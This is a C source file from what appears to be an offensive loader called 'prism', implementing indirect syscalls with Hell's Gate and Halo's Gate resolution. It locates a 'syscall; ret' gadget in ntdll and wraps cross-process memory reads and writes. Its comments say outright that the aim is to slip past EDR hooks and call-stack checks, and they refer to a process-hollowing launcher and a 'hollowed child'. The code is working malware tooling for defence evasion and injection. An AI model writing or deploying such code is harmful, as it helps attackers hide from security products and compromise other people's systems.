#include "../../include/prism.h"

// Indirect Syscalls
//
// Instead of calling ntdll functions directly (which EDR hooks inline),
// we resolve the syscall number (SSN) from the clean ntdll on disk, then
// execute the syscall instruction from within ntdll's own .text section.
//
// This gives us:
//   - Correct SSN (not hooked)
//   - Return address inside ntdll (passes call-stack checks)
//   - No detectable trampoline in our own code
//
// We use "Hell's Gate" style SSN resolution with "Halo's Gate" fallback
// (scan neighboring syscalls if the target is hooked).

typedef struct {
    DWORD  ssn;          // syscall number
    PVOID  syscall_addr; // address of 'syscall' instruction in ntdll
    char   name[64];
} SYSCALL_ENTRY;

#define MAX_SYSCALLS 64
static SYSCALL_ENTRY g_syscalls[MAX_SYSCALLS];
static DWORD g_syscall_count = 0;

// Cached bounds of ntdll's .text section. Used to keep Halo's Gate and the
// 'syscall; ret' gadget scan from walking off into adjacent sections or
// unmapped memory.
static PBYTE g_nt_text     = NULL;
static DWORD g_nt_text_len = 0;

static BOOL in_nt_text(PBYTE p, DWORD len) {
    if (!g_nt_text || !g_nt_text_len) return FALSE;
    return (p >= g_nt_text) &&
           (p + len) <= (g_nt_text + g_nt_text_len) &&
           (p + len) > g_nt_text; // reject wrap
}

// Check if a function's prologue looks like a clean syscall stub:
// mov r10, rcx    (4C 8B D1)
// mov eax, <SSN>  (B8 xx xx 00 00)
static BOOL is_clean_stub(PBYTE addr, DWORD* ssn) {
    if (!in_nt_text(addr, 8)) return FALSE;
    if (addr[0] == 0x4C && addr[1] == 0x8B && addr[2] == 0xD1 &&
        addr[3] == 0xB8) {
        *ssn = *(DWORD*)(addr + 4);
        return TRUE;
    }
    return FALSE;
}

// Halo's Gate: if the target stub is hooked (starts with jmp / 0xE9),
// scan neighboring stubs (±1, ±2, ...) to find a clean one and
// calculate the target SSN by offset. All neighbor addresses are bounds-
// checked against ntdll's .text so we never read past it.
static BOOL resolve_ssn_halos(PBYTE func_addr, DWORD* ssn) {
    // Each ntdll syscall stub is 32 bytes apart
    const DWORD STUB_SIZE = 32;

    for (int delta = 1; delta < 32; delta++) {
        // Check stub above
        PBYTE neighbor = func_addr - (delta * STUB_SIZE);
        DWORD neighbor_ssn;
        if (is_clean_stub(neighbor, &neighbor_ssn)) {
            *ssn = neighbor_ssn + delta;
            return TRUE;
        }

        // Check stub below
        neighbor = func_addr + (delta * STUB_SIZE);
        if (is_clean_stub(neighbor, &neighbor_ssn)) {
            *ssn = neighbor_ssn - delta;
            return TRUE;
        }
    }
    return FALSE;
}

// Find the 'syscall; ret' gadget in ntdll .text section
static PVOID find_syscall_ret(HMODULE hNtdll) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (strcmp((char*)section[i].Name, ".text") == 0) {
            PBYTE text = (PBYTE)hNtdll + section[i].VirtualAddress;
            DWORD text_size = section[i].Misc.VirtualSize;

            // Cache for Halo's Gate bounds checks.
            g_nt_text     = text;
            g_nt_text_len = text_size;

            // Guard against a tiny/zero .text — without this, text_size - 2
            // wraps (unsigned) and the scan walks the whole address space.
            if (text_size < 3) return NULL;

            for (DWORD j = 0; j + 3 <= text_size; j++) {
                // syscall = 0F 05, ret = C3
                if (text[j] == 0x0F && text[j + 1] == 0x05 && text[j + 2] == 0xC3)
                    return &text[j];
            }
            break;
        }
    }
    return NULL;
}

BOOL syscalls_init(void) {
    // Idempotent — the launcher calls us before runpe_hollow and the
    // hollowed child calls us again from prism_init. Without this guard
    // the second invocation would re-append every entry to g_syscalls
    // and overflow the table.
    if (g_syscall_count > 0) return TRUE;

    HMODULE hNtdll = resolve_ntdll();
    if (!hNtdll) return FALSE;

    PVOID syscall_gadget = find_syscall_ret(hNtdll);
    if (!syscall_gadget) return FALSE;

    // Resolve the syscalls we care about
    const char* targets[] = {
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtWriteVirtualMemory",
        "NtReadVirtualMemory",
        "NtCreateThreadEx",
        "NtOpenProcess",
        "NtQueryInformationProcess",
        "NtCreateFile",
        "NtWriteFile",
        "NtReadFile",
        "NtClose",
        "NtDelayExecution",
        "NtWaitForSingleObject",
        "NtCreateSection",
        "NtMapViewOfSection",
        "NtUnmapViewOfSection",
        "NtQuerySystemInformation",
        NULL
    };

    for (int i = 0; targets[i] && g_syscall_count < MAX_SYSCALLS; i++) {
        PBYTE func = (PBYTE)resolve_get_proc(hNtdll, targets[i]);
        if (!func) continue;

        DWORD ssn;
        BOOL resolved = is_clean_stub(func, &ssn);
        if (!resolved)
            resolved = resolve_ssn_halos(func, &ssn);

        if (resolved) {
            g_syscalls[g_syscall_count].ssn = ssn;
            g_syscalls[g_syscall_count].syscall_addr = syscall_gadget;
            strncpy(g_syscalls[g_syscall_count].name, targets[i], 63);
            g_syscall_count++;
        }
    }

    return (g_syscall_count > 0);
}

SYSCALL_ENTRY* syscall_resolve(const char* name) {
    for (DWORD i = 0; i < g_syscall_count; i++) {
        if (strcmp(g_syscalls[i].name, name) == 0)
            return &g_syscalls[i];
    }
    return NULL;
}

DWORD syscall_get_ssn(const char* name) {
    SYSCALL_ENTRY* e = syscall_resolve(name);
    return e ? e->ssn : 0;
}

PVOID syscall_get_addr(const char* name) {
    SYSCALL_ENTRY* e = syscall_resolve(name);
    return e ? e->syscall_addr : NULL;
}

// ---------------------------------------------------------------------------
// Indirect-syscall wrappers for cross-process memory R/W.
//
// kernel32!ReadProcessMemory / WriteProcessMemory are thin wrappers
// around NtReadVirtualMemory / NtWriteVirtualMemory. EDR products
// inline-hook the kernel32 stubs (and often the ntdll entries too)
// to intercept cross-process memory access. By going straight to the
// syscall instruction via the 'syscall; ret' gadget resolved above,
// we skip both layers — the only code that runs is the syscall stub
// in our .text (which the gadget's `ret` returns to) and the gadget
// itself inside ntdll.
//
// arg layout passed to IndirectSyscall5 maps 1:1 to NtRead/NtWrite
// VirtualMemory's args (HANDLE, PVOID base, PVOID buf, SIZE_T size,
// PSIZE_T bytes).

extern NTSTATUS NTAPI IndirectSyscall5(PVOID, PVOID, PVOID, PVOID, PVOID, DWORD, PVOID);

#ifndef _MSC_VER
// MinGW fallback: no MASM stub available. The link still needs the
// symbol, so provide a stub that returns failure — the R/W wrappers
// below fall through to the kernel32 ReadProcessMemory / WriteProcessMemory
// path on any non-success status. Porting syscall_stub.asm to gas is
// the proper fix; until then mingw builds lose the indirect-syscall
// stealth benefit but stay functionally correct.
NTSTATUS NTAPI IndirectSyscall5(PVOID a, PVOID b, PVOID c, PVOID d, PVOID e, DWORD ssn, PVOID gadget) {
    (void)a; (void)b; (void)c; (void)d; (void)e; (void)ssn; (void)gadget;
    return (NTSTATUS)0xC0000001u;  // STATUS_UNSUCCESSFUL
}
#endif

NTSTATUS syscall_read_virtual_memory(HANDLE hProc, PVOID baseAddr,
                                     PVOID buf, SIZE_T size,
                                     PSIZE_T bytesRead) {
    DWORD  ssn    = syscall_get_ssn("NtReadVirtualMemory");
    PVOID  gadget = syscall_get_addr("NtReadVirtualMemory");
    if (ssn && gadget) {
        NTSTATUS st = IndirectSyscall5(
            (PVOID)hProc, baseAddr, buf,
            (PVOID)size, (PVOID)bytesRead, ssn, gadget);
        if (st >= 0) return st;  // NT_SUCCESS
        // Fall through to the kernel32 stub on any non-success status
        // (e.g., MinGW fallback, or the syscall was hooked post-resolve).
    }
    SIZE_T local = 0;
    BOOL ok = ReadProcessMemory(hProc, baseAddr, buf, size, &local);
    if (bytesRead) *bytesRead = local;
    return ok ? 0 : (NTSTATUS)-1;
}

NTSTATUS syscall_write_virtual_memory(HANDLE hProc, PVOID baseAddr,
                                      LPCVOID buf, SIZE_T size,
                                      PSIZE_T bytesWritten) {
    DWORD  ssn    = syscall_get_ssn("NtWriteVirtualMemory");
    PVOID  gadget = syscall_get_addr("NtWriteVirtualMemory");
    if (ssn && gadget) {
        NTSTATUS st = IndirectSyscall5(
            (PVOID)hProc, baseAddr, (PVOID)buf,
            (PVOID)size, (PVOID)bytesWritten, ssn, gadget);
        if (st >= 0) return st;  // NT_SUCCESS
    }
    SIZE_T local = 0;
    BOOL ok = WriteProcessMemory(hProc, baseAddr, buf, size, &local);
    if (bytesWritten) *bytesWritten = local;
    return ok ? 0 : (NTSTATUS)-1;
}
